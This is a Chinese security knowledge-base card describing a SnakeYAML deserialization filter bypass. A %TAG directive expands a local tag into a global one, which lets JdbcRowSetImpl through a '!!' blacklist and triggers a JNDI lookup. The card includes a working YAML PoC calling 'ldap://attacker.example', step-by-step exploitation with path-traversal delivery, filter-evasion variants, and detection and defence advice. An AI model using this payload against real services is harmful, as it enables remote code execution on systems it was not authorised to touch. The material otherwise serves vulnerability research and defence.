---
id: web-java-deser-snakeyaml-tag-directive-local-tag-jndi-bypass
title: 'SnakeYAML %TAG 指令把本地标签 !类名 展开为 tag:yaml.org,2002: 全局标签，绕过 !! 黑名单触发 JdbcRowSetImpl JNDI'
type: scenario
domain: web
path: web/java/deserialization
technique: snakeyaml-tag-directive-expand-local-tag-jndi
tags:
- java
- snakeyaml
- yaml
- deserialization
- filter-bypass
- jndi
- jdbcrowsetimpl
- tag-directive
- ldap
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1103
  verified_at: '2026-12-13T02:03:05+08:00'
  notes: 已对照原文与图片1-2核对：黑名单含!!与类名清单且不含JdbcRowSetImpl，YAML以%TAG指令将!展开为tag:yaml.org,2002:后接JdbcRowSetImpl触发JNDI，与原文一致；loadAs固定根类型不拦文档内显式标签亦正确；PoC未在本机执行
url: /docs/web/java/deserialization/web-java-deser-snakeyaml-tag-directive-local-tag-jndi-bypass/
draft: false
kb_aliases:
- SnakeYAML %TAG 绕过
- 标签句柄重定义绕过!!
- 本地标签展开全局标签
- '!com.sun.rowset.JdbcRowSetImpl'
- '%TAG ! tag:yaml.org,2002:'
- YAML 标签指令黑名单绕过
---

## 一句话结论

当 SnakeYAML 入口只对输入做字符串黑名单（拦截 `!!` 以及 `ClassLoader`、`ScriptEngineManager`、`URLClassLoader`、Spring/Groovy 上下文类、若干 OutputStream 类名等）且漏掉 `JdbcRowSetImpl`/JNDI 时，可以在 YAML 顶部用 `%TAG !  tag:yaml.org,2002:` 指令把主标签句柄 `!` 的展开前缀重定义为 `tag:yaml.org,2002:`，于是本地标签 `!com.sun.rowset.JdbcRowSetImpl` 被解析器展开成与 `!!com.sun.rowset.JdbcRowSetImpl` 完全等价的全局标签——载荷里不出现 `!!`，照样实例化 bean 并借 `setAutoCommit` 触发 `InitialContext.lookup`，完成 JNDI 注入。

## 原理

- **YAML 的标签句柄与 %TAG 指令**：YAML 文档可以用 `%TAG <handle> <prefix>` 声明标签句柄到前缀的映射，解析器把 `!xxx` 这类标签按句柄展开成完整 URI。标准前缀 `tag:yaml.org,2002:` 配上主句柄 `!` 时，`%TAG ! tag:yaml.org,2002:` 会让 `!com.sun.rowset.JdbcRowSetImpl` 展开为 `tag:yaml.org,2002:com.sun.rowset.JdbcRowSetImpl`，语义与简写 `!!com.sun.rowset.JdbcRowSetImpl`、全写 `!<tag:yaml.org,2002:com.sun.rowset.JdbcRowSetImpl>` 相同。
- **为什么能绕过**：黑名单是原始字符串匹配，只找连续两个感叹号 `!!`；`%TAG` 写法里标签是单个 `!` + 类名，指令行里是 `tag:yaml.org,2002:` 前缀本身，二者都不含 `!!`。过滤器把“标签语法的一种写法”当成了危险面，而 YAML 有三种等价写法。
- **SnakeYAML 侧的行为**：默认 Constructor 把 `tag:yaml.org,2002:<类名>` 解释为 Java 类；节点是映射时无参实例化后按键调用同名 setter，节点是序列时按参数找构造方法。`loadAs(payload, SomeClass.class)` 只固定根节点类型，文档内部显式带全局标签的节点仍按标签构造，因此不能靠 `loadAs` 挡。
- **JNDI sink**：`com.sun.rowset.JdbcRowSetImpl` 的 `setDataSourceName(String)` + `setAutoCommit(true)` 会在 `setAutoCommit` 里调用 `connect()` → `InitialContext.lookup(dataSourceName)`。把 `dataSourceName` 指向攻击者 LDAP/RMI 服务，即可在目标侧触发 JNDI 查询与远程对象加载。JDK 8u191+ 默认限制 LDAP 远程 codebase、RMI 远程加载受 `trustURLCodebase` 约束，高版本需换本地 ObjectFactory/Tomcat BeanFactory+EL 等本地工厂链。
- **为什么该黑名单整体失效**：黑名单列的是“常见危险类名 + `!!` + 若干流类”，但 SnakeYAML 的 gadget 面是“任何带危险 setter 的 bean”，JDK 自带的 `JdbcRowSetImpl` 与 JNDI/`ldap://` 字串都不在黑名单内；JNDI 远程加载只依赖 LDAP/RMI 出网，不需要被拦的那些类。

## 触发条件

- 应用使用 SnakeYAML 默认 Constructor（`new Yaml().load/loadAs`、未用 `SafeConstructor`/类型白名单）解析不可信 YAML。
- 输入过滤为字符串黑名单，且未覆盖 `%TAG` 展开写法（只拦 `!!`，或同时拦了全写标签但没拦指令）。
- 目标 classpath 含 JDK 自带 `com.sun.rowset.JdbcRowSetImpl`（JDK 8 自带），且目标可访问攻击者 LDAP/RMI（受 JDK 版本对远程加载的限制）。
- YAML 内容需投递到入口可读取的位置（本例为固定配置目录，配合任意文件写；见关联卡）。

## 利用步骤

1. 确认 YAML 入口与过滤：提交带独特标记的 YAML 观察回显/报错，判断是否默认 Constructor、字符串黑名单大致覆盖哪些词（是否拦 `!!`、是否拦 `!<`、是否拦 `tag:yaml.org,2002:`）。
2. 启动恶意 LDAP/RMI 服务（JDK 高版本准备本地工厂 payload）。
3. 构造 YAML：首行 `%TAG !  tag:yaml.org,2002:`，下一节点用 `!com.sun.rowset.JdbcRowSetImpl`，字段按 setter 顺序写 `dataSourceName` 与 `autoCommit`。
4. 把 YAML 投递到入口可读取的路径（本例为上传+解压穿越写入固定配置目录），调用解析接口。
5. 观察目标向 LDAP/RMI 服务的连接与远程对象加载；成功后按 JDK 版本换用本地工厂/内存马收尾。

## PoC

```yaml
%TAG !  tag:yaml.org,2002:
---
!com.sun.rowset.JdbcRowSetImpl
dataSourceName: "ldap://attacker.example:1389/Evil"
autoCommit: true
```

```python
# 扫描/测试时可用同一写法替换类名验证标签展开是否生效：
# %TAG !  tag:yaml.org,2002:
# !<被点名的无害类> 或 !故意不存在的类名 -> 观察报错中是否出现 tag:yaml.org,2002:<类名>
```

说明：`dataSourceName` 必须先于 `autoCommit` 设置，否则 `connect()` 时地址为空；`autoCommit: true` 是触发 setter 的键。原文在其环境中 `dataSourceName` 指向可达的 LDAP 地址。PoC 未在本机执行。

## 变体与关联

- **等价标签写法**：不拦 `!<` 时用全写标签 `!<tag:yaml.org,2002:类名>`，详见 [[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]（同族绕过 + c3p0 二次反序列化）；完全不拦 `!!` 时直接 `!!类名`。
- **gadget 复用**：`JdbcRowSetImpl` 之外，`OracleJDBCRowSet`、MyBatis `JndiDataSourceFactory`、Spring `PropertyPathFactoryBean`、c3p0 `JndiRefForwardingDataSource` 等 setter→lookup 链均可套用同一标签写法，清单见 [[web-java-deser-snakeyaml-jndi-setter-gadget-inventory]]。
- **指令被拦时的变体**：若过滤器连 `%TAG`/`tag:yaml.org,2002:` 前缀也拦，可尝试其它句柄名（`%TAG !x! tag:yaml.org,2002:` + `!x!类名`）、全写标签或非全局标签的构造路径；同时留意 `%YAML` 等指令解析差异。
- **入口变体**：YAML 来自上传文件/远端配置/数据库字段等；`loadAs` 目标类不构成限制。
- **边界**：`SafeConstructor`/显式类型白名单、SnakeYAML 2.x 默认安全解析、完全不出网且无本地工厂 gadget 时链断。

## 检测与防御

- 检测：YAML 输入中出现 `%TAG` 指令、单 `!` 后跟类名、`tag:yaml.org,2002:` 前缀、`JdbcRowSetImpl`/`ldap://`/`rmi://` 字样；解析期出现 `InitialContext.lookup`、`NamingManager.getObjectInstance` 调用栈与异常外连。
- 防御：使用 `SafeConstructor`/显式类型白名单（基于解析后的类型而不是关键词）；禁止默认 Constructor 处理不可信输入；过滤按 YAML 语义处理标签（解析出完整 tag 后再判断），而不是匹配 `!!` 字面量；限制服务端出站 LDAP/RMI。
